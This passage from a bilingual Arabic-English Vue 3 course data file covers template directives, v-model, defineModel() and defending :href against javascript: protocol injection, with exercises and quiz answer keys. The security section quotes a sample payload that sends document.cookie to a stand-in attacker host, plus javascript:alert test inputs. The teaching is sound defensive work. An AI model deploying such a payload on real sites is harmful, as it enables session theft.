          explanation: {
            ar: "يُصفّى `visibleTasks` داخل `computed` لتفادي جمع `v-if` و`v-for` معًا، ويُستخدم `task.id` كمفتاح مستقر و`v-show` لتبديل تلميح المساعدة السريع.",
            en: "`visibleTasks` filters via `computed` to avoid combining `v-if` and `v-for`, uses stable `task.id` keys, and uses `v-show` for the frequently toggled help tip.",
          },
          expectedOutput:
            "Shows two incomplete tasks initially; toggling 'Show completed tasks' reveals all three while preserving checkbox identity cleanly.",
        },
        table: {
          title: {
            ar: "المفاضلة بين `v-if` و`v-show`",
            en: "Choosing between `v-if` and `v-show`",
          },
          headers: {
            ar: ["الجانب", "`v-if`", "`v-show`"],
            en: ["Aspect", "`v-if`", "`v-show`"],
          },
          rows: [
            {
              cellsAr: [
                "سلوك DOM",
                "يضيف العقدة أو يزيلها فعليًا من DOM",
                "يبقي العقدة في DOM ويبدّل `display: none`",
              ],
              cellsEn: [
                "DOM behavior",
                "Mounts and unmounts nodes from the DOM",
                "Keeps nodes in DOM and toggles `display: none`",
              ],
            },
            {
              cellsAr: [
                "تكلفة التحميل الأولي مقابل التبديل",
                "تحميل أولي أرخص عند `false`، تبديل أعلى تكلفة",
                "تحميل أولي أعلى، تبديل فوري ورخيص جدًا",
              ],
              cellsEn: [
                "Initial vs toggle cost",
                "Lower initial cost when false; higher toggle cost",
                "Higher initial cost; very cheap frequent toggles",
              ],
            },
            {
              cellsAr: [
                "حالة المكوّن الابن",
                "تُصفَّر وتُعاد تهيئتها عند كل إظهار جديد",
                "تبقى محفوظة في الذاكرة أثناء الإخفاء",
              ],
              cellsEn: [
                "Child component state",
                "Reset and re-initialized on every show",
                "Preserved in memory while hidden",
              ],
            },
            {
              cellsAr: [
                "دعم `<template>` و`v-else`",
                "مدعومان بالكامل",
                "غير مدعومين",
              ],
              cellsEn: [
                "`<template>` & `v-else` support",
                "Fully supported",
                "Not supported",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "الربط ثنائي الاتجاه `v-model` ومعدِّلاته وماكرو `defineModel()`",
          en: "Two-way binding with `v-model`, modifiers, and `defineModel()`",
        },
        paragraphs: {
          ar: [
            "يربط `v-model` قيمة عنصر النموذج بمتغيّر تفاعلي في الاتجاهين تلقائيًا، ويتكيّف حسب نوع العنصر (`value` + `input` للحقول النصية، `checked` + `change` لمربعات الاختيار). كما يوفّر ثلاثة معدِّلات مدمجة: **`.trim`** لحذف المسافات الطرفية، و**`.number`** لتحويل الإدخال إلى رقم عبر `parseFloat` إن أمكن، و**`.lazy`** لتأجيل التحديث إلى حدث `change` بدل كل ضغطة مفتاح.",
            "عند بناء مكوّنات حقول مخصّصة قابلة لإعادة الاستخدام، يُعدّ الماكرو **`defineModel()`** (المستقر منذ Vue 3.4 والمعتمد في Vue 3.5) الأسلوب القياسي؛ إذ يُنشئ `Ref` يتزامن تلقائيًا مع `v-model` في المكوّن الأب ويدعم أيضًا النماذج المسمّاة (`defineModel<string>('email')`) ومعدِّلات مخصّصة عبر التفكيك `[model, modifiers]` دون أي شيفرة مكرّرة.",
          ],
          en: [
            "`v-model` creates two-way synchronization tailored to each HTML form element (`value` + `input` for text inputs, `checked` + `change` for checkboxes). It also includes three built-in modifiers: **`.trim`** to strip leading/trailing whitespace, **`.number`** to coerce numeric strings, and **`.lazy`** to sync on `change` instead of every `input` event.",
            "For custom reusable input components, the **`defineModel()`** compiler macro (stable since Vue 3.4+) is the idiomatic standard. It returns a `Ref` synchronized automatically with the parent's `v-model`, supports named models (`defineModel<string>('email')`), and can inspect custom modifiers via `[model, modifiers] = defineModel(...)` with zero boilerplate.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
// مكوّن إدخال مخصص قابل لإعادة الاستخدام: BaseTextField.vue
interface Props {
  label: string;
  id: string;
  placeholder?: string;
}

const { label, id, placeholder = "" } = defineProps<Props>();

// Vue 3.4+ / 3.5+ defineModel(): يستبدل خاصية modelValue + إطلاق update:modelValue
const [modelValue, modifiers] = defineModel<string, "uppercase">({
  required: true,
  set(value) {
    return modifiers.uppercase ? value.toUpperCase() : value;
  },
});
</script>

<template>
  <div class="field">
    <label :for="id">{{ label }}</label>
    <!-- الأب يستطيع: <BaseTextField id="code" label="Course Code" v-model.uppercase="courseCode" /> -->
    <input
      :id="id"
      v-model="modelValue"
      type="text"
      :placeholder="placeholder"
    />
  </div>
</template>`,
          explanation: {
            ar: "يُنشئ `defineModel` ربطًا ثنائيًا مع دعم المعدِّل المخصّص `.uppercase` الذي يحوّل القيمة تلقائيًا قبل إرسالها للأب.",
            en: "`defineModel` establishes two-way binding with a custom `.uppercase` modifier that transforms values automatically before syncing to the parent.",
          },
          expectedOutput:
            "Typing 'vue3' in <BaseTextField v-model.uppercase=\"courseCode\" /> syncs 'VUE3' into the parent's courseCode ref.",
        },
      },
      {
        title: {
          ar: "أمان القوالب: التهريب التلقائي وحماية `:href` من حقن `javascript:`",
          en: "Template security: HTML escaping and defending `:href` against `javascript:` injection",
        },
        paragraphs: {
          ar: [
            "يهرب Vue تلقائيًا محتوى `{{ }}` وقيم السمات النصية مثل `:title` ضد حقن وسوم HTML. لكن التهريب النصي **لا يحمي** من حقن مخطّطات الروابط الخطرة (Protocol Injection): إذا أدخل مستخدم رابط موقعه الشخصي بالشكل `javascript:fetch('https://attacker.example?c='+document.cookie)` ثم ربطته بـ `<a :href=\"userWebsite\">`، فسيسمح المتصفح بتنفيذ الشيفرة الخبيثة عند النقر على الرابط!",
            "الحل الدفاعي السليم هو إنشاء دالة مساعدة تتحقق من الرابط باستخدام كائن `URL` القياسي وتقبل فقط البروتوكولات المسموح بها صراحةً (Allowlist مثل `https:` و`http:` و`mailto:`) وتُرجع `null` أو `'#'` لأي بروتوكول خطر مثل `javascript:` أو `data:` أو `vbscript:`، مع إضافة `rel=\"noopener noreferrer\"` عند فتح الروابط الخارجية في نافذة جديدة.",
          ],
          en: [
            "Vue automatically HTML-escapes `{{ }}` text and string attributes like `:title`, preventing raw tag injection. However, HTML escaping **does not stop URI protocol injection**: if an attacker submits `javascript:alert(document.domain)` as their profile website and you render `<a :href=\"userWebsite\">`, clicking the link executes arbitrary JavaScript in your origin.",
            "Always sanitize dynamic URLs bound to `:href` or `:src` using the standard `URL` constructor with an explicit protocol allowlist (`https:`, `http:`, `mailto:`), rejecting `javascript:`, `data:`, and malformed inputs. Pair external `target=\"_blank\"` links with `rel=\"noopener noreferrer\"`.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { computed } from "vue";

interface Props {
  label: string;
  rawUrl: string;
}

const { label, rawUrl } = defineProps<Props>();

const ALLOWED_PROTOCOLS = new Set(["https:", "http:", "mailto:"]);

const safeHref = computed<string | null>(() => {
  try {
    const parsed = new URL(rawUrl, "https://example.invalid");
    if (!ALLOWED_PROTOCOLS.has(parsed.protocol)) {
      return null;
    }
    // امنع بديلًا نسبيًا من قبول مخططات غير http متنكرة كمسارات
    return rawUrl.startsWith("http://") || rawUrl.startsWith("https://") || rawUrl.startsWith("mailto:")
      ? parsed.href
      : null;
  } catch {
    return null;
  }
});
</script>

<template>
  <a
    v-if="safeHref"
    :href="safeHref"
    target="_blank"
    rel="noopener noreferrer"
  >
    {{ label }}
  </a>
  <span v-else class="invalid-link">{{ label }} (unsafe link blocked)</span>
</template>`,
          explanation: {
            ar: "يتحقق `safeHref` من البروتوكول عبر قائمة سماح صريحة (`https:` و`http:` و`mailto:`) ويحجب أي رابط `javascript:` قبل ربطه بـ `:href`.",
            en: "`safeHref` validates the URL against an explicit protocol allowlist (`https:`, `http:`, `mailto:`) and blocks `javascript:` payloads before they reach `:href`.",
          },
          expectedOutput:
            "Renders a safe external anchor for 'https://vuejs.org', and renders 'Profile (unsafe link blocked)' without an anchor for 'javascript:alert(1)'.",
        },
        callout: {
          kind: "security",
          title: {
            ar: "قاعدة أمنية: افحص كل رابط ديناميكي في `:href` و`:src` ولا تستخدم `v-html` لبيانات المستخدم",
            en: "Security rule: validate dynamic `:href`/`:src` URLs and never pass untrusted input to `v-html`",
          },
          body: {
            ar: "اعتمد دائمًا قائمة سماح (Allowlist) للبروتوكولات (`https:` و`http:` و`mailto:`) بدل محاولة استبدال كلمة `javascript:` بنصوص عادية قد يتجاوزها المهاجم بمسافات أو أحرف كبيرة (`JaVaScRiPt:`) أو ترميزات خاصة. وتذكّر أبدًا عدم تمرير مدخلات المستخدم غير المعقّمة إلى `v-html`.",
            en: "Always enforce a strict protocol allowlist via the `URL` API rather than naive string blacklists (which fail against mixed casing like `JaVaScRiPt:` or control whitespace), and never render untrusted user data with `v-html`.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "وضع `v-if` و`v-for` على العنصر نفسه في Vue 3",
          en: "Combining `v-if` and `v-for` on the same element in Vue 3",
        },
        body: {
          ar: "في Vue 3 يمتلك `v-if` أولوية تنفيذ أعلى من `v-for`، لذا عند كتابة `<li v-for=\"u in users\" v-if=\"u.active\">` سيكون المتغيّر `u` غير معرَّف داخل شرط `v-if` ويؤدي إلى خطأ. صفِّ القائمة مسبقًا في خاصية `computed` ثم طبّق `v-for` على النتيجة.",
          en: "In Vue 3, `v-if` evaluates before `v-for`, so writing `<li v-for=\"u in users\" v-if=\"u.active\">` fails because `u` is undefined inside `v-if`. Pre-filter the list in a `computed` property and iterate over the filtered result.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "استخدام فهرس المصفوفة `index` كقيمة `:key` في قوائم قابلة للتعديل",
          en: "Using array `index` as `:key` in mutable or reorderable lists",
        },
        body: {
          ar: "عند حذف العنصر الأول من قائمة تستخدم `:key=\"index\"`، تتغيّر فهارس بقية العناصر فتعيد Vue استخدام عقد DOM القديمة مع بيانات عناصر جديدة، مما يسبّب انتقال نصوص حقول الإدخال أو حالة التحديد إلى عناصر خاطئة. استخدم دائمًا معرّفًا فريدًا ومستقرًا مثل `item.id`.",
          en: "Deleting the first item from a list keyed by `index` shifts every remaining index, causing Vue to reuse stale DOM inputs or component state for the wrong items. Always key mutable lists by a unique, stable ID such as `item.id`.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين 1: بناء مكوّن قائمة مرجعية آمنة للروابط مع `v-for` وفحص `:href`",
          en: "Exercise 1: Build a safe resource link list with `v-for` and `:href` validation",
        },
        prompt: {
          ar: "أنشئ مكوّن SFC يعرض قائمة موارد تعليمية (لكل مورد `id` و`title` و`url`) ويسمح للمستخدم بإضافة مورد جديد عبر نموذج `v-model.trim`، مع رفض أي رابط لا يبدأ ببروتوكول `https://` أو `http://`.",
          en: "Create an SFC displaying a list of study resources (`id`, `title`, `url`) with a `v-model.trim` form to add new entries, blocking any URL that does not use `https:` or `http:`.",
        },
        requirements: {
          ar: [
            "استخدم `@submit.prevent` لمعالجة الإرسال دون إعادة تحميل الصفحة.",
            "تحقّق من صحة الرابط باستخدام `new URL(...)` وقائمة سماح للبروتوكول (`https:` و`http:`).",
            "استخدم `v-for` مع `:key=\"item.id\"` وأضف `rel=\"noopener noreferrer\"` للروابط.",
          ],
          en: [
            "Handle form submission with `@submit.prevent`.",
            "Validate URLs using `new URL(...)` and an `https:` / `http:` allowlist.",
            "Render items with `v-for` using `:key=\"item.id\"` and `rel=\"noopener noreferrer\"`.",
          ],
        },
        hint: {
          ar: "احفظ رسالة خطأ داخل `ref<string>('')` وأظهرها عبر `v-if=\"errorMessage\"` عندما يرفض المدقق رابطًا مثل `javascript:alert(1)`.",
          en: "Store a validation error in `ref<string>('')` and show it with `v-if=\"errorMessage\"` whenever a URL like `javascript:alert(1)` is rejected.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
import { ref } from "vue";

interface ResourceLink {
  id: string;
  title: string;
  url: string;
}

const resources = ref<ResourceLink[]>([
  { id: "r-1", title: "Vue 3 Template Syntax", url: "https://vuejs.org/guide/essentials/template-syntax.html" },
]);

const titleInput = ref("");
const urlInput = ref("");
const errorMessage = ref("");

function isSafeHttpUrl(candidate: string): boolean {
  try {
    const parsed = new URL(candidate);
    return parsed.protocol === "https:" || parsed.protocol === "http:";
  } catch {
    return false;
  }
}

function addResource(): void {
  errorMessage.value = "";
  if (!titleInput.value || !isSafeHttpUrl(urlInput.value)) {
    errorMessage.value = "Please enter a title and a valid http(s) URL.";
    return;
  }
  resources.value.push({
    id: \`r-\${Date.now()}\`,
    title: titleInput.value,
    url: new URL(urlInput.value).href,
  });
  titleInput.value = "";
  urlInput.value = "";
}
</script>

<template>
  <section class="resource-manager">
    <form @submit.prevent="addResource">
      <input v-model.trim="titleInput" type="text" placeholder="Resource title" />
      <input v-model.trim="urlInput" type="url" placeholder="https://..." />
      <button type="submit">Add Resource</button>
    </form>

    <p v-if="errorMessage" role="alert">{{ errorMessage }}</p>

    <ul>
      <li v-for="item in resources" :key="item.id">
        <a :href="item.url" target="_blank" rel="noopener noreferrer">
          {{ item.title }}
        </a>
      </li>
    </ul>
  </section>
</template>`,
          explanation: {
            ar: "يتحقق الحل من البروتوكول قبل الإضافة ويستخدم معرّفًا فريدًا كمفتاح `v-for` وتوجيه `@submit.prevent` و`v-model.trim`.",
            en: "The solution validates the URL protocol before insertion, keys `v-for` by a unique ID, and uses `@submit.prevent` with `v-model.trim`.",
          },
        },
      },
      {
        title: {
          ar: "تمرين 2: إنشاء مكوّن عدّاد كمية قابل لإعادة الاستخدام عبر `defineModel()`",
          en: "Exercise 2: Build a reusable quantity stepper component with `defineModel()`",
        },
        prompt: {
          ar: "أنشئ مكوّن `QuantityStepper.vue` يقبل قيمة رقمية مرتبطة بـ `v-model` عبر `defineModel<number>({ default: 1 })` وخاصيتَي `min` و`max`، ويمنع تجاوز الحدود عند النقر على أزرار الزيادة والنقصان.",
          en: "Create `QuantityStepper.vue` binding a numeric `v-model` via `defineModel<number>({ default: 1 })` with `min` and `max` props, clamping increments and decrements cleanly.",
        },
        requirements: {
          ar: [
            "استخدم `defineModel<number>({ default: 1 })` دون كتابة `modelValue` أو `update:modelValue` يدويًا.",
            "استخدم `defineProps<{ min?: number; max?: number }>()` مع قيم افتراضية `min = 1` و`max = 10`.",
            "عطّل زر النقصان عند `quantity <= min` وزر الزيادة عند `quantity >= max` باستخدام `:disabled`.",
          ],
          en: [
            "Use `defineModel<number>({ default: 1 })` without manual `modelValue` / `update:modelValue` boilerplate.",
            "Use `defineProps<{ min?: number; max?: number }>()` defaulting to `min = 1` and `max = 10`.",
            "Disable decrement at `quantity <= min` and increment at `quantity >= max` using `:disabled`.",
          ],
        },
        hint: {
          ar: "القيمة المُعادة من `defineModel<number>({ default: 1 })` هي `Ref<number>` يمكنك قراءتها وتعديلها عبر `.value` في السكربت ومباشرةً في القالب.",
          en: "The return value of `defineModel<number>({ default: 1 })` is a `Ref<number>` updated via `.value` in script and auto-unwrapped in template.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
interface Props {
  min?: number;
  max?: number;
}

const { min = 1, max = 10 } = defineProps<Props>();
const quantity = defineModel<number>({ default: 1 });

function decrement(): void {
  if (quantity.value > min) {
    quantity.value -= 1;
  }
}

function increment(): void {
  if (quantity.value < max) {
    quantity.value += 1;
  }
}
</script>

<template>
  <div class="stepper" role="group" aria-label="Quantity selector">
    <button type="button" :disabled="quantity <= min" @click="decrement">-</button>
    <output class="value">{{ quantity }}</output>
    <button type="button" :disabled="quantity >= max" @click="increment">+</button>
  </div>
</template>`,
          explanation: {
            ar: "يوفّر `defineModel<number>` تزامنًا ثنائيًا كاملًا مع الأب مع التحقق من الحدود وإتاحة إمكانية الوصول عبر `role=\"group\"` و`<output>`.",
            en: "`defineModel<number>` provides seamless two-way parent synchronization with bounded clamping and accessible `role=\"group\"` + `<output>` semantics.",
          },
        },
      },
    ],
    takeawaysAr: [
      "تستخدم قوالب Vue `{{ }}` للنص المهرَّب، و`:` لربط السمات (مع اختصار الاسم المتطابق في Vue 3.4+)، و`@` للأحداث مع معدِّلات تصريحية.",
      "اختر `v-if` للعرض الشرطي النادر الذي يستلزم إزالة العقد وحالتها، واختر `v-show` للتبديل السريع والمتكرّر.",
      "زوّد `v-for` دائمًا بمفتاح `:key` فريد ومستقر وتجنّب وضع `v-if` و`v-for` على العنصر نفسه.",
      "استخدم `v-model` مع `.trim`/`.number`/`.lazy` لحقول HTML، واستخدم `defineModel()` لبناء مكوّنات نماذج مخصّصة نظيفة.",
      "احمِ `:href` و`:src` بقائمة سماح للبروتوكول (`https:`/`http:`/`mailto:`) ضد هجمات `javascript:` ولا تمرّر بيانات غير موثوقة إلى `v-html`.",
    ],
    takeawaysEn: [
      "Vue templates use auto-escaped `{{ }}`, `:` for attributes (with Vue 3.4+ same-name shorthand), and `@` with declarative event modifiers.",
      "Choose `v-if` for conditional mounting/unmounting and `v-show` for frequent CSS visibility toggles.",
      "Always pass a stable unique `:key` to `v-for` and never mix `v-if` and `v-for` on the same element.",
      "Use `v-model` modifiers (`.trim`, `.number`, `.lazy`) on native inputs and `defineModel()` for reusable custom form controls.",
      "Validate dynamic `:href`/`:src` URLs with a protocol allowlist against `javascript:` injection and never feed untrusted input to `v-html`.",
    ],
    glossary: [
      {
        term: "Directive (`v-*`)",
        definition: {
          ar: "سمة خاصة في قوالب Vue تبدأ بـ `v-` وتطبّق سلوكًا تفاعليًا على DOM مثل `v-bind` و`v-on` و`v-if` و`v-for` و`v-model`.",
          en: "A special `v-` prefixed attribute in Vue templates applying reactive DOM behavior such as `v-bind`, `v-on`, `v-if`, `v-for`, and `v-model`.",
        },
      },
      {
        term: "Event Modifier",
        definition: {
          ar: "لاحقة تُضاف بعد نقطة في توجيه الحدث مثل `.prevent` أو `.stop` لتنفيذ سلوك DOM شائع تصريحيًا.",
          en: "A dot-prefixed postfix on `v-on` (e.g., `.prevent`, `.stop`, `.once`) handling common DOM event boilerplate declaratively.",
        },
      },
      {
        term: "`defineModel()`",
        definition: {
          ar: "ماكرو مُصرّف مستقر منذ Vue 3.4 يُنشئ `Ref` ثنائي الاتجاه يبسّط تنفيذ `v-model` في المكوّنات المخصّصة.",
          en: "A compiler macro (stable since Vue 3.4) returning a two-way synced ref that simplifies `v-model` support in custom components.",
        },
      },
      {
        term: "Same-Name Shorthand",
        definition: {
          ar: "ميزة في Vue 3.4+ تسمح بكتابة `:id` كاختصار لـ `:id=\"id\"` عندما يتطابق اسم السمة مع اسم المتغيّر.",
          en: "Vue 3.4+ `v-bind` syntax allowing `:id` as shorthand for `:id=\"id\"` when attribute and variable names match.",
        },
      },
      {
        term: "Protocol Injection (`javascript:`)",
        definition: {
          ar: "ثغرة XSS تحدث عند ربط رابط غير مفحوص بسمة مثل `:href` فيحقن المهاجم مخطط `javascript:` لتنفيذ شيفرة عند النقر.",
          en: "An XSS vector where an unvalidated user URL bound to `:href` uses the `javascript:` scheme to execute code when clicked.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: `<script setup lang="ts">
import { computed, ref } from "vue";

interface Bookmark {
  id: string;
  label: string;
  url: string;
  pinned: boolean;
}

const searchQuery = ref("");
const onlyPinned = ref(false);
const newLabel = ref("");
const newUrl = ref("");
const validationError = ref("");

const bookmarks = ref<Bookmark[]>([
  { id: "b-1", label: "Vue 3 Docs", url: "https://vuejs.org/guide/introduction.html", pinned: true },
  { id: "b-2", label: "Vue SFC Spec", url: "https://vuejs.org/api/sfc-spec.html", pinned: false },
]);

const filteredBookmarks = computed(() =>
  bookmarks.value.filter((item) => {
    if (onlyPinned.value && !item.pinned) return false;
    return item.label.toLowerCase().includes(searchQuery.value.toLowerCase());
  }),
);

function parseSafeUrl(raw: string): string | null {
  try {
    const parsed = new URL(raw);
    return parsed.protocol === "https:" || parsed.protocol === "http:" ? parsed.href : null;
  } catch {
    return null;
  }
}

function addBookmark(): void {
  validationError.value = "";
  const safeUrl = parseSafeUrl(newUrl.value);
  if (!newLabel.value || !safeUrl) {
    validationError.value = "Provide a label and an http(s) URL.";
    return;
  }
  bookmarks.value.push({
    id: \`b-\${Date.now()}\`,
    label: newLabel.value,
    url: safeUrl,
    pinned: false,
  });
  newLabel.value = "";
  newUrl.value = "";
}
</script>

<template>
  <section class="bookmarks-widget">
    <form @submit.prevent="addBookmark">
      <input v-model.trim="newLabel" type="text" placeholder="Label" />
      <input v-model.trim="newUrl" type="url" placeholder="https://example.com" />
      <button type="submit">Save</button>
    </form>

    <p v-if="validationError" role="alert">{{ validationError }}</p>

    <div class="filters">
      <input v-model.trim="searchQuery" type="search" placeholder="Filter bookmarks..." />
      <label>
        <input v-model="onlyPinned" type="checkbox" />
        Pinned only
      </label>
    </div>

    <ul v-if="filteredBookmarks.length > 0">
      <li v-for="item in filteredBookmarks" :key="item.id">
        <a :href="item.url" target="_blank" rel="noopener noreferrer">{{ item.label }}</a>
        <button type="button" @click="item.pinned = !item.pinned">
          {{ item.pinned ? "Unpin" : "Pin" }}
        </button>
      </li>
    </ul>
    <p v-else>No matching bookmarks.</p>
  </section>
</template>`,
    quiz: [
      {
        questionAr:
          "ما الفرق الجوهري بين `v-if` و`v-show` عند إخفاء مكوّن يحتوي على نموذج داخلي؟",
        questionEn:
          "What is the core difference between `v-if` and `v-show` when hiding a component that holds internal form state?",
        optionsAr: [
          "`v-if` يبدّل `display: none` فقط بينما `v-show` يدمر المكوّن",
          "`v-if` يزيل المكوّن وحالته من DOM ويدمره، بينما `v-show` يبقيه في DOM ويخفيه عبر CSS فيحتفظ بحالته",
          "كلاهما يدمر حالة المكوّن الابن تلقائيًا",
          "`v-show` يعمل فقط مع `<template>`",
        ],
        optionsEn: [
          "`v-if` only toggles `display: none` while `v-show` destroys the component",
          "`v-if` unmounts and destroys the component and its state, whereas `v-show` keeps it mounted and toggles CSS `display: none`",
          "Both automatically destroy child component state",
          "`v-show` works exclusively on `<template>` tags",
        ],
        answer: 1,
        explanationAr:
          "يزيل `v-if` العقدة ويشغّل دورة إلغاء التركيب، بينما يكتفي `v-show` بتغيير `display: none` مما يحافظ على الحالة ويجعل التبديل المتكرر أسرع.",
        explanationEn:
          "`v-if` unmounts nodes and triggers teardown hooks, while `v-show` only toggles `display: none`, preserving state for fast frequent toggles.",
      },
      {
        questionAr:
          "لماذا لا يُنصح بوضع `v-if` و`v-for` على العنصر نفسه في Vue 3؟",
        questionEn:
          "Why should you avoid placing `v-if` and `v-for` on the same element in Vue 3?",
        optionsAr: [
          "لأن Vue 3 لا تدعم `v-if` داخل القوائم بأي شكل",
          "لأن `v-if` له أولوية أعلى من `v-for` في Vue 3 فلا يكون متغيّر الحلقة معرَّفًا داخل شرط `v-if`",
          "لأن `v-for` يحذف خاصية `:key` عند وجود `v-if`",
          "لأنها تبطل عمل `v-model` في كامل الصفحة",
        ],
        optionsEn: [
          "Because Vue 3 does not support conditional rendering around lists at all",
          "Because `v-if` has higher precedence than `v-for` in Vue 3, so the loop variable is undefined inside `v-if`",
          "Because `v-for` strips the `:key` attribute whenever `v-if` is present",
          "Because it disables `v-model` across the entire page",
        ],
        answer: 1,
        explanationAr:
          "في Vue 3 يُقيَّم `v-if` أولًا قبل `v-for`؛ والبديل السليم هو التصفية في `computed` أو استخدام `<template v-for>`.",
        explanationEn:
          "In Vue 3, `v-if` evaluates before `v-for`; filter items in a `computed` property or wrap with `<template v-for>` instead.",
      },
      {
        questionAr:
          "ماذا يوفّر ماكرو `defineModel()` عند بناء مكوّن إدخال مخصّص في Vue 3.4+؟",
        questionEn:
          "What does the `defineModel()` macro provide when building a custom input component in Vue 3.4+?",
        optionsAr: [
          "يُنشئ جدول قاعدة بيانات تلقائيًا في PostgreSQL",
          "يُنشئ `Ref` متزامنًا ثنائي الاتجاه مع `v-model` في الأب دون الحاجة لتعريف `modelValue` و`update:modelValue` يدويًا",
          "يعطّل التحقق من أنواع TypeScript للخصائص",
          "يفرض تحديث الحقل عند `blur` فقط دون غيره",
        ],
        optionsEn: [
          "It auto-generates a PostgreSQL database schema",
          "It declares a two-way synced `Ref` for parent `v-model` without manual `modelValue` prop and `update:modelValue` emit boilerplate",
          "It disables TypeScript type checking for props",
          "It forces updates strictly on `blur` events",
        ],
        answer: 1,
        explanationAr:
          "يولّد المُصرّف الخاصية والحدث تلقائيًا خلف الكواليس ويعيد لك `Ref` متزامنًا يدعم القيم الافتراضية والمعدِّلات المخصّصة.",
        explanationEn:
          "The compiler automatically wires the underlying prop and update event and returns a synced `Ref` supporting defaults and custom modifiers.",
      },
      {
        questionAr:
          "لماذا لا يكفي التهريب التلقائي في Vue لحماية `<a :href=\"userUrl\">` عند تمرير رابط أدخله المستخدم؟",
        questionEn:
          "Why is Vue's automatic HTML escaping insufficient to protect `<a :href=\"userUrl\">` when binding a user-supplied URL?",
        optionsAr: [
          "لأن Vue لا تهرب السمات النصية مطلقًا",
          "لأن المهاجم يمكنه إدخال مخطط مثل `javascript:alert(1)` يعمل عند النقر رغم عدم احتوائه على وسوم HTML",
          "لأن `:href` يحوّل الرابط تلقائيًا إلى `v-html`",
          "لأن المتصفح يتجاهل الروابط التي تبدأ بـ `https://`",
        ],
        optionsEn: [
          "Because Vue never escapes attribute values",
          "Because an attacker can supply a `javascript:` URI that executes script on click without containing HTML tags",
          "Because `:href` automatically converts its value into `v-html`",
          "Because browsers ignore `https://` links inside Vue templates",
        ],
        answer: 1,
        explanationAr:
          "رابط `javascript:` لا يحتوي على محارف HTML خطرة مثل `<` أو `>`، لذا يمر عبر التهريب النصي ما لم تفحص البروتوكول صراحةً عبر قائمة سماح مثل `https:` و`http:`.",
        explanationEn:
          "`javascript:` URIs contain no HTML metacharacters like `<` or `>`, so they bypass HTML escaping unless explicitly filtered with a protocol allowlist.",
      },
    ],
  },
  {
    slug: "vue-computed-watch-effects",
    titleAr: "الخصائص المحسوبة `computed` و`watch` و`watchEffect`",
    titleEn: "Computed properties, `watch`, and `watchEffect`",
    summaryAr:
      "بناء حالة مشتقّة عالية الكفاءة باستخدام `computed()` ومقارنة التخزين المؤقت حسب التبعيات (Dependency Caching) مع الدوال العادية، وقاعدة إبقاء `computed` نقية وخالية من الآثار الجانبية، واستخدام `watch()` مع المصادر المتنوعة وخيارات `immediate` و`deep` و`once` و`flush`، وكذلك `watchEffect()` للتتبّع التلقائي وإلغاء الطلبات المتأخرة باستخدام `onWatcherCleanup()` في Vue 3.5 مع `AbortController` لمنع حالات السباق (Race Conditions).",
    summaryEn:
      "Deriving efficient reactive state with `computed()` and comparing dependency-based caching against plain methods, keeping computed getters pure and side-effect-free, configuring `watch()` sources and options (`immediate`, `deep`, `once`, `flush`), and using `watchEffect()` with Vue 3.5's `onWatcherCleanup()` and `AbortController` to cancel stale async fetches and prevent race conditions.",
    duration: "105 دقيقة",
    source: "https://vuejs.org/guide/essentials/computed.html",
    prerequisitesAr: [
      "إتقان `ref()` و`reactive()` ونظام التفاعلية في Vue 3.",
      "معرفة أساسيات البرمجة غير المتزامنة (`async`/`await` و`fetch` و`AbortController`).",
    ],
    prerequisitesEn: [
      "Solid understanding of `ref()`, `reactive()`, and Vue 3 reactivity tracking.",
      "Familiarity with asynchronous JavaScript (`async`/`await`, `fetch`, and `AbortController`).",
    ],
    objectivesAr: [
      "التمييز بين التخزين المؤقت التفاعلي في `computed()` وإعادة التنفيذ في الدوال العادية، وتحديد متى نستخدم `computed` قابل للكتابة.",
      "الالتزام بنقاء دوال `computed` وتجنّب أي آثار جانبية أو تعديل حالة أو طلبات شبكة بداخلها.",
      "كتابة مراقبات `watch()` دقيقة الأنواع لمصادر متعددة مع ضبط خيارات `immediate` و`deep` (بما فيها العمق الرقمي في Vue 3.5) و`once` و`flush`.",
      "استخدام `watchEffect()` وإدراك حدود التتبع التلقائي قبل `await`، وتنظيف الموارد وإلغاء طلبات `fetch` المتقادمة عبر `onWatcherCleanup()` و`AbortController`.",
    ],
    objectivesEn: [
      "Distinguish dependency-cached `computed()` properties from plain template methods and recognize when writable `computed` is appropriate.",
      "Keep `computed()` getters strictly pure—free of state mutations, DOM writes, or async side effects.",
      "Author strongly typed `watch()` observers for refs, getters, and source arrays with `immediate`, `deep` (including Vue 3.5 numeric depth), `once`, and `flush`.",
      "Use `watchEffect()` while respecting synchronous tracking boundaries before `await`, and cancel stale requests via Vue 3.5 `onWatcherCleanup()` + `AbortController`.",
    ],
    explanationAr: [
      "في التطبيقات التفاعلية، تنقسم القيم إلى نوعين: **حالة أصلية (Source of Truth)** نخزّنها في `ref()`، و**حالة مشتقّة (Derived State)** تُحسب من الحالة الأصلية مثل مجموع سلة المشتريات أو قائمة مفلترة. تخزين القيم المشتقّة في `ref` منفصل وتحديثها يدويًا يفتح باب عدم التزامن والأخطاء؛ بينما توفّر **`computed()`** قيمة تفاعلية مشتقّة تُخزَّن مؤقتًا وتُعاد حسابها تلقائيًا فقط عندما تتغيّر إحدى تبعياتها التفاعلية المقروءة داخلها.",
      "من القواعد الذهبية في هندسة Vue أن تكون دالة `computed` **نقية (Pure)** بالكامل: وظيفتها الوحيدة حساب قيمة وإرجاعها دون تعديل أي حالة تفاعلية أخرى ودون طلبات شبكة أو مؤقتات أو تعديل DOM. عندما تحتاج فعلًا لتنفيذ **أثر جانبي (Side Effect)** استجابةً لتغيّر حالة—مثل استدعاء API بحث، أو الحفظ في `localStorage`، أو تشغيل مؤقت—تأتي أدوات المراقبة **`watch()`** و**`watchEffect()`**.",
